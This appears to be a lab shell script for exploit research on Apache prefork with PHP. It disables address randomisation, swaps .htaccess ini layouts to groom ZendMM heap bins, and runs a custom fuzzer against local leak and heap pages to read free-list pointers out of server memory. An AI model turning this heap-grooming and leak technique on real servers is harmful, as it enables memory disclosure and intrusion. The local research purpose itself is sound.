#!/bin/sh
# One prefork worker, two different ini layouts served by that same worker. The ZendMM bins survive
# request shutdown, so the free chunks left behind by a request with a large ini array can fall inside
# the value texts of a request with a small one. Apache re-reads .htaccess per request, so the layout
# can be swapped between exchanges.
#
#   sh tmp/lab/altseq.sh 64 24 [CKLEN]        # big layout, then small layout
#   env PORT (8141), CKFILE, GROOM (26), Q (free-lists window), N (exchanges per layout)
set -eu
ROOT=$(pwd)
BIG=${1:-64}
SMALL=${2:-24}
CL=${3:-16}
PORT=${PORT:-8141}
GROOM=${GROOM:-26}
CKFILE=${CKFILE:-$ROOT/tmp/lab/ck-v5.hex}
Q=${Q:-7ffff7000040:1c0}
N=${N:-3}
LO=${LO:-0x7ffff7002000}
HI=${HI:-0x7ffff7002520}
CK=$(tr -d '\n\r ' < "$CKFILE")
LAB=${LAB:-$ROOT/tmp/lab}
PFX=${PFX:-$ROOT/tmp/httpd-lab}
CONF=${CONF:-$ROOT/tmp/lab/httpd.conf}
OUT=${OUT:-tmp/lab/altseq}

pkill -9 -x httpd 2>/dev/null || true
sleep 1
rm -rf "$OUT"
mkdir -p "$OUT/big" "$OUT/small"
RC=$(mktemp "$ROOT/tmp/lab/httpd-XXXXXX.conf")
sed "s/^Listen .*/Listen 127.0.0.1:$PORT/" "$CONF" > "$RC"
setsid sh -c "cd '$LAB/htdocs' && ulimit -c unlimited; exec env LD_LIBRARY_PATH=$PFX/lib setarch -R '$PFX/bin/httpd' -d '$LAB' -f '$RC' -DFOREGROUND" </dev/null >/dev/null 2>&1 &
HP=$!
i=0
while [ $i -lt 40 ]; do
    ss -ltn 2>/dev/null | grep -q ":$PORT " && break
    i=$((i + 1))
    sleep 0.25
done

probe() {
    # $1 = tag, $2 = ruler length already written, $3 = exchanges, $4 = php path
    env LD_LIBRARY_PATH=$PFX/lib "$ROOT/bin/labfuzz" -host "127.0.0.1:$PORT" \
        -repeat "$3" -timeout 15s -chunked -mode mix -cmode get -size 1048576 \
        -ckgroom "$GROOM" -cklen "$CL" -ckurl -ckseq "$CK" \
        -path "$4" -cpath /leak.php -dump "$OUT/$1" >/dev/null 2>&1 || true
}

sh "$ROOT/tmp/lab/setruler.sh" "$BIG"
probe big "$BIG" "$N" /index.php
sh "$ROOT/tmp/lab/setruler.sh" "$SMALL"
probe small "$SMALL" 1 "/heap.php?q=$Q"

kill -9 "$HP" 2>/dev/null || true
pkill -9 -x httpd 2>/dev/null || true

PAGE=$(ls -S "$OUT"/small/*.html 2>/dev/null | head -1)
if [ -z "$PAGE" ]; then
    echo "ALTSEQDONE no page"
    exit 0
fi
awk -v lo="$LO" -v hi="$HI" '
    $1=="Q" {
        v = strtonum("0x" $3)
        if ($2 ~ /000098$/) printf "head98=%s ", $3
        if (v >= strtonum(lo) && v <= strtonum(hi)) printf "IN[%s]=%s ", substr($2, 7), $3
    }
    $1=="HEAP" { printf "heap=%s-%s ", $2, $3 }
' "$PAGE"
echo
echo "ALTSEQDONE $PAGE"
